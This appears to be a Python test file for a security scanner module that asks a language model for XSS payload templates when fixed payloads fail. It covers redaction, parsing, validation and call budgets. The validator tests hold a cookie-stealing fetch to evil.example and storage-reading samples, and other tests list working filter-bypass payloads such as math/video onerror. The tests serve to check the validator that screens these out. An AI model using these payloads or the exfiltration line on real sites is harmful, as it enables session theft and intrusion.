"""Tests for the standalone AI XSS payload fallback lane."""
from __future__ import annotations

import json
import re
import threading
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer

import pytest

from lasr.xss_ai import (
    NONCE_PLACEHOLDER,
    XssAiBudgetExhausted,
    XssAiClient,
    XssAiConfig,
    XssAiError,
    XssPointContext,
    build_prompt,
    parse_templates,
    render_template,
    run_ai_fallback,
    sanitize_context,
    sanitize_snippet,
    validate_template,
    validate_templates,
)

SECRET = "test-secret-key-1234567890"
MATH_VIDEO = (
    '<math><annotation-xml encoding="text/html">'
    '<video><source onerror="{{NONCE}}"></video>'
    "</annotation-xml></math>"
)


def _ctx(**overrides):
    values = {
        "context": "html",
        "filter_profile": {
            "tags": "stripped",
            "keywords_removed": ["img", "svg", "script", "details"],
            "stripped_tags": ["img", "svg", "script", "details"],
            "allowed_tags": ["math", "video"],
            "event_handlers_removed": False,
            "waf_blocked": False,
            "quotes": "raw",
        },
        "chars": {"<": "raw", ">": "raw", '"': "raw", "'": "raw",
                  "`": "encoded"},
        "snippet": "<div>hello reflected</div>",
        "param": "q",
        "location": "query",
        "tried_techniques": ("svg-onload", "img-onerror", "nested-svg-open"),
    }
    values.update(overrides)
    return XssPointContext(**values)


def _chat_body(content, model="fake-free-model"):
    return json.dumps({
        "model": model,
        "choices": [{"message": {"content": content},
                     "finish_reason": "stop"}],
    }).encode()


def _transport_returning(contents, captured=None):
    queue = list(contents)

    def transport(url, headers, body, timeout):
        if captured is not None:
            captured.append({
                "url": url, "headers": dict(headers),
                "body": json.loads(body.decode()), "timeout": timeout,
            })
        content = queue.pop(0) if queue else "[]"
        if isinstance(content, tuple):
            return content
        return 200, {}, _chat_body(content)

    return transport


# ---------------------------------------------------------------------------
# Sanitization / redaction
# ---------------------------------------------------------------------------

def test_snippet_redaction_strips_secrets_cookies_tokens_emails():
    snippet = (
        '<div data-user="alice@example.com">hi</div>'
        " Cookie: session=abc123secretvalue; theme=dark"
        " Authorization: Bearer abcdefghijklmnopqrstuvwxyz012345"
        " token=tok_live_1234567890abcdef"
        " api_key=sk-1234567890abcdefghijklmnopqrstuv"
        ' <a href="/cb?next=/home&token=querysecret123">x</a>'
        " sessionid=deadbeefcafebabe1234567890"
        " eyJhbGciOiJIUzI1NiJ9.eyJzdWIiOiIxMjM0NTY3ODkwIn0."
        "signaturepart1234567890"
    )
    cleaned = sanitize_snippet(snippet)
    for leaked in ("alice@example.com", "abc123secretvalue",
                   "abcdefghijklmnopqrstuvwxyz012345",
                   "tok_live_1234567890abcdef",
                   "sk-1234567890abcdefghijklmnopqrstuv",
                   "querysecret123", "deadbeefcafebabe1234567890",
                   "eyJhbGciOiJIUzI1NiJ9"):
        assert leaked not in cleaned
    assert "[REDACTED]" in cleaned or "[EMAIL]" in cleaned


def test_snippet_truncation_and_prompt_never_carries_secrets():
    ctx = _ctx(snippet=("x" * 900) + " password=hunter2secretvalue "
               "bob@example.org")
    messages = build_prompt(ctx, max_templates=4)
    joined = "\n".join(m["content"] for m in messages)
    assert "hunter2secretvalue" not in joined
    assert "bob@example.org" not in joined
    assert "[truncated]" in sanitize_snippet("word " * 300)


def test_sanitize_context_allowlist_and_surviving_chars():
    ctx = _ctx(
        url_template="https://target.example/search/abc123tokenvalue"
                     "?q=secretvalue#frag",
        filter_profile={
            "tags": "stripped",
            "keywords_removed": ["svg", "img"],
            "api_key": SECRET,
            "raw_headers": "Cookie: session=leakme",
        },
    )
    safe = sanitize_context(ctx)
    assert safe["context"] == "html"
    assert safe["surviving_chars"] == ["<", ">", '"', "'"]
    assert safe["path_template"].startswith("/search/")
    assert "target.example" not in json.dumps(safe)
    assert "secretvalue" not in json.dumps(safe)
    assert SECRET not in json.dumps(safe)
    assert "leakme" not in json.dumps(safe)
    assert "api_key" not in safe["filter_profile"]


def test_prompt_contract_mentions_nonce_filter_and_budget():
    messages = build_prompt(_ctx(), max_templates=5)
    joined = "\n".join(m["content"] for m in messages)
    assert NONCE_PLACEHOLDER in joined
    assert "at most 5 templates" in joined
    assert "JSON list" in joined
    assert "math" in joined and "video" in joined
    assert "document.cookie" in joined  # as a prohibition
    assert "untrusted" in joined


def test_from_finding_adapter():
    ctx = XssPointContext.from_finding({
        "contexts": ["attr-dq"],
        "filter_profile": {"tags": "raw"},
        "chars": {"<": "raw"},
        "param": "name",
        "location": "query",
        "url": "https://t.example/p?name=x",
    }, snippet="<input value='x'>")
    assert ctx.context == "attr-dq"
    assert ctx.param == "name"
    assert ctx.surviving_chars == ["<"]


# ---------------------------------------------------------------------------
# Parser shapes
# ---------------------------------------------------------------------------

@pytest.mark.parametrize("reply,expected", [
    ('["<svg onload=\\"{{NONCE}}\\">"]',
     ['<svg onload="{{NONCE}}">']),
    ('```json\n["<math><video onerror=\\"{{NONCE}}\\">"]\n```',
     ['<math><video onerror="{{NONCE}}">']),
    ('{"payloads": [{"payload": "<b>{{NONCE}}</b>"}, '
     '{"template": "<i>{{NONCE}}</i>"}]}',
     ["<b>{{NONCE}}</b>", "<i>{{NONCE}}</i>"]),
    ('Here you go:\n["<u>{{NONCE}}</u>"]\nhope that helps',
     ["<u>{{NONCE}}</u>"]),
    ("- `<svg onload=\"{{NONCE}}\">`\n"
     "2. <video onerror=\"{{NONCE}}\">\n",
     ['<svg onload="{{NONCE}}">', '<video onerror="{{NONCE}}">']),
    ('["<a>{{NONCE}}</a>", "<a>{{NONCE}}</a>"]',
     ["<a>{{NONCE}}</a>"]),
    ("", []),
    ("no payloads here", ["no payloads here"]),
])
def test_parse_templates_shapes(reply, expected):
    assert parse_templates(reply) == expected


# ---------------------------------------------------------------------------
# Validator
# ---------------------------------------------------------------------------

@pytest.mark.parametrize("template,reason", [
    ("<svg onload=\"alert(1)\">", "missing_nonce_placeholder"),
    ('<svg onload="fetch(\'https://evil.example/?c=\'+'
     'document.cookie);{{NONCE}}">', "exfiltration_string"),
    ('<svg onload="localStorage.getItem(\'t\');{{NONCE}}">',
     "exfiltration_string"),
    ('<svg onload="x=sessionStorage;{{NONCE}}">',
     "exfiltration_string"),
    ('<img src="https://evil.example/x" onerror="{{NONCE}}">',
     "external_url"),
    ('<img src="//evil.example/x" onerror="{{NONCE}}">',
     "external_url"),
    ('<script src="https://evil.example/x.js"></script>{{NONCE}}',
     "external_url"),
    ("<svg onload=\"alert('{{NONCE}}')\">",
     "placeholder_wrapped_in_alert"),
    ("<svg onload=\"'{{NONCE}}'\">", "placeholder_as_js_string"),
    ("x" * 2000 + "{{NONCE}}", "too_long"),
    ("", "empty"),
])
def test_validator_rejects(template, reason):
    assert validate_template(template) == reason


@pytest.mark.parametrize("template", [
    MATH_VIDEO,
    '<svg onload="{{NONCE}}">',
    '<iframe src="javascript:{{NONCE}}"></iframe>',
    "';{{NONCE}};//",
    '"><video><source onerror="{{NONCE}}"></video>',
    '<img src=x onerror="{{NONCE}}">',
])
def test_validator_accepts(template):
    assert validate_template(template) is None


def test_validator_oob_base_is_the_only_external_url():
    oob = "https://oob.example/cb"
    allowed = ('<img src="https://oob.example/cb/ping" '
               'onerror="{{NONCE}}">')
    assert validate_template(allowed, oob_base=oob) is None
    assert validate_template(allowed) == "external_url"
    other = ('<img src="https://other.example/cb/ping" '
             'onerror="{{NONCE}}">')
    assert validate_template(other, oob_base=oob) == "external_url"
    lookalike = ('<img src="https://oob.example.evil.example/cb" '
                 'onerror="{{NONCE}}">')
    assert validate_template(lookalike, oob_base=oob) == "external_url"


def test_validate_templates_dedupes_and_reports_reasons():
    accepted, rejected = validate_templates([
        MATH_VIDEO, MATH_VIDEO,
        "<svg onload=\"alert(1)\">",
        '<video onerror="{{NONCE}}">',
    ])
    assert accepted == [MATH_VIDEO, '<video onerror="{{NONCE}}">']
    assert [r["reason"] for r in rejected] == [
        "duplicate", "missing_nonce_placeholder"]


def test_render_template_substitutes_canary_and_checks_nonce():
    payload = render_template(MATH_VIDEO, "lasr0123456789ab")
    assert NONCE_PLACEHOLDER not in payload
    assert "data-lasr-xss" in payload
    assert "lasr0123456789ab" in payload
    custom = render_template(MATH_VIDEO, "lasr0123456789ab",
                             canary_js=lambda n: f"probe('{n}')")
    assert "probe('lasr0123456789ab')" in custom
    with pytest.raises(ValueError):
        render_template(MATH_VIDEO, "bad nonce!")
    with pytest.raises(ValueError):
        render_template("<svg></svg>", "lasr0123456789ab")


# ---------------------------------------------------------------------------
# Config and client
# ---------------------------------------------------------------------------

def test_config_from_env_reuses_lasr_llm_names_no_default_model():
    empty = XssAiConfig.from_env({})
    assert empty.model == ""
    assert not empty.configured
    cfg = XssAiConfig.from_env({
        "LASR_LLM_MODEL": "some-free-model",
        "LASR_LLM_BASE_URL": "https://free.example/v1",
        "LASR_LLM_API_KEY": SECRET,
        "LASR_LLM_TIMEOUT": "12.5",
    }, max_calls=3)
    assert cfg.model == "some-free-model"
    assert cfg.endpoint == "https://free.example/v1/chat/completions"
    assert cfg.timeout == 12.5
    assert cfg.max_calls == 3
    public = cfg.public_dict()
    assert public["model"] == "some-free-model"
    assert SECRET not in json.dumps(public)
    assert SECRET not in repr(cfg)


def test_client_unconfigured_makes_no_call():
    captured = []
    client = XssAiClient(XssAiConfig(model=""),
                         transport=_transport_returning([], captured))
    with pytest.raises(XssAiError, match="LASR_LLM_MODEL"):
        client.generate_templates(_ctx())
    assert captured == []
    assert client.calls_made == 0


def test_client_call_budget_cap():
    captured = []
    client = XssAiClient(
        XssAiConfig(model="m", base_url="https://free.example/v1",
                    api_key=SECRET, max_calls=1),
        transport=_transport_returning(
            [json.dumps([MATH_VIDEO])], captured))
    result = client.generate_templates(_ctx())
    assert result.templates == [MATH_VIDEO]
    assert result.model == "fake-free-model"
    assert SECRET not in json.dumps(result.to_dict())
    assert captured[0]["headers"]["Authorization"] == f"Bearer {SECRET}"
    assert captured[0]["body"]["model"] == "m"
    with pytest.raises(XssAiBudgetExhausted):
        client.generate_templates(_ctx())
    assert len(captured) == 1  # second call never reached the wire


def test_client_http_error_redacts_key():
    def transport(url, headers, body, timeout):
        return 500, {}, f"upstream said key {SECRET} is bad".encode()

    client = XssAiClient(
        XssAiConfig(model="m", api_key=SECRET), transport=transport)
    with pytest.raises(XssAiError) as excinfo:
        client.generate_templates(_ctx())
    assert "HTTP 500" in str(excinfo.value)
    assert SECRET not in str(excinfo.value)


# ---------------------------------------------------------------------------
# Lane helper budgets and feedback
# ---------------------------------------------------------------------------

def test_lane_attempt_budget_and_stop_on_execution():
    templates = [f'<video data-i="{i}" onerror="{{{{NONCE}}}}">'
                 for i in range(6)]
    client = XssAiClient(
        XssAiConfig(model="m", max_calls=2, max_attempts=3),
        transport=_transport_returning([json.dumps(templates)]))
    tried = []

    def try_payload(payload, nonce, template):
        tried.append(template)
        return False

    result = run_ai_fallback(_ctx(), try_payload, client=client)
    assert not result.executed
    assert result.stop_reason == "max_attempts"
    assert len(tried) == 3
    assert result.calls_made == 1


def test_lane_skips_when_deterministic_not_failed():
    captured = []
    client = XssAiClient(
        XssAiConfig(model="m"),
        transport=_transport_returning([json.dumps([MATH_VIDEO])],
                                       captured))
    result = run_ai_fallback(_ctx(), lambda *a: True, client=client,
                             deterministic_failed=False)
    assert result.stop_reason == "deterministic_not_failed"
    assert captured == []


def test_lane_second_call_gets_failed_template_feedback():
    captured = []
    failing = '<svg onload="{{NONCE}}">'
    client = XssAiClient(
        XssAiConfig(model="m", max_calls=2, max_attempts=5),
        transport=_transport_returning(
            [json.dumps([failing]), json.dumps([MATH_VIDEO])], captured))

    def try_payload(payload, nonce, template):
        return template == MATH_VIDEO

    result = run_ai_fallback(_ctx(), try_payload, client=client)
    assert result.executed
    assert result.calls_made == 2
    assert len(result.attempts) == 2
    second_prompt = captured[1]["body"]["messages"][1]["content"]
    assert failing in second_prompt
    assert "did not execute" in second_prompt


def test_lane_provider_error_is_returned_not_raised():
    def transport(url, headers, body, timeout):
        return 429, {}, b"rate limited"

    client = XssAiClient(XssAiConfig(model="m", api_key=SECRET),
                         transport=transport)
    result = run_ai_fallback(_ctx(), lambda *a: True, client=client)
    assert not result.executed
    assert result.stop_reason == "error"
    assert "429" in result.error
    assert SECRET not in json.dumps(result.to_dict())


# ---------------------------------------------------------------------------
# Fake LLM HTTP server end to end
# ---------------------------------------------------------------------------

_STRIPPED_TAGS = ("img", "svg", "script", "details")


def _apply_filter(value: str) -> str:
    """Filter the deterministic ladder misses: strips four tag names."""
    for tag in _STRIPPED_TAGS:
        value = re.sub(rf"</?{tag}\b[^>]*>", "", value, flags=re.I)
    return value


def _executes_after_filter(payload: str, nonce: str) -> bool:
    """Simulated browser: handler survives the filter and fires canary."""
    rendered = _apply_filter(payload)
    return nonce in rendered and bool(
        re.search(r"on(?:error|load|toggle|focus)\s*=", rendered, re.I))


class _FakeLlmHandler(BaseHTTPRequestHandler):
    def log_message(self, *args):  # keep test output clean
        pass

    def do_POST(self):
        length = int(self.headers.get("Content-Length") or 0)
        body = json.loads(self.rfile.read(length).decode())
        self.server.captured.append({
            "path": self.path,
            "authorization": self.headers.get("Authorization"),
            "body": body,
        })
        content = json.dumps([
            '<svg onload="{{NONCE}}">',   # stripped by the filter
            MATH_VIDEO,                    # math/video survive: works
            '<video onerror="{{NONCE}}">',  # never reached
        ])
        raw = _chat_body(content, model="fake-free-model")
        self.send_response(200)
        self.send_header("Content-Type", "application/json")
        self.send_header("Content-Length", str(len(raw)))
        self.end_headers()
        self.wfile.write(raw)


def test_fake_llm_server_end_to_end_filter_deterministic_misses():
    # Deterministic tier-1 shapes all die on this filter.
    for payload in (
            '<svg onload="alert(\'lasr0123456789ab\')">',
            '<img src=x onerror="alert(\'lasr0123456789ab\')">',
            '<details open ontoggle="alert(\'lasr0123456789ab\')">x',
            "<script>alert('lasr0123456789ab')</script>"):
        assert not _executes_after_filter(payload, "lasr0123456789ab")

    server = ThreadingHTTPServer(("127.0.0.1", 0), _FakeLlmHandler)
    server.captured = []
    thread = threading.Thread(target=server.serve_forever, daemon=True)
    thread.start()
    try:
        port = server.server_address[1]
        config = XssAiConfig(
            model="fake-free-model",
            base_url=f"http://127.0.0.1:{port}/v1",
            api_key=SECRET, max_calls=2, max_attempts=6, timeout=5)
        client = XssAiClient(config)
        ctx = _ctx(snippet=(
            "<div>results for q</div> Cookie: session=leakme123456 "
            "admin@example.com token=tok_secret_123456"))
        tried = []

        def try_payload(payload, nonce, template):
            tried.append(template)
            return {"executed": _executes_after_filter(payload, nonce)}

        result = run_ai_fallback(ctx, try_payload, client=client)
    finally:
        server.shutdown()
        server.server_close()

    assert result.executed
    assert result.stop_reason == "executed"
    assert result.template == MATH_VIDEO
    assert result.model == "fake-free-model"
    assert result.calls_made == 1
    # Stopped on execution: the third template was never tried.
    assert len(tried) == 2
    assert len(result.attempts) == 2
    assert result.attempts[0]["executed"] is False
    assert result.attempts[1]["executed"] is True
    assert result.nonce in result.payload
    assert NONCE_PLACEHOLDER not in result.payload
    assert SECRET not in json.dumps(result.to_dict())

    # The wire request used the OpenAI-compatible shape, carried the
    # sanitized context, and leaked no snippet secrets.
    assert len(server.captured) == 1
    request = server.captured[0]
    assert request["path"] == "/v1/chat/completions"
    assert request["authorization"] == f"Bearer {SECRET}"
    assert request["body"]["model"] == "fake-free-model"
    prompt = "\n".join(m["content"] for m in request["body"]["messages"])
    assert "stripped_tags" in prompt
    assert "surviving_chars" in prompt
    for leaked in ("leakme123456", "admin@example.com",
                   "tok_secret_123456", SECRET):
        assert leaked not in prompt
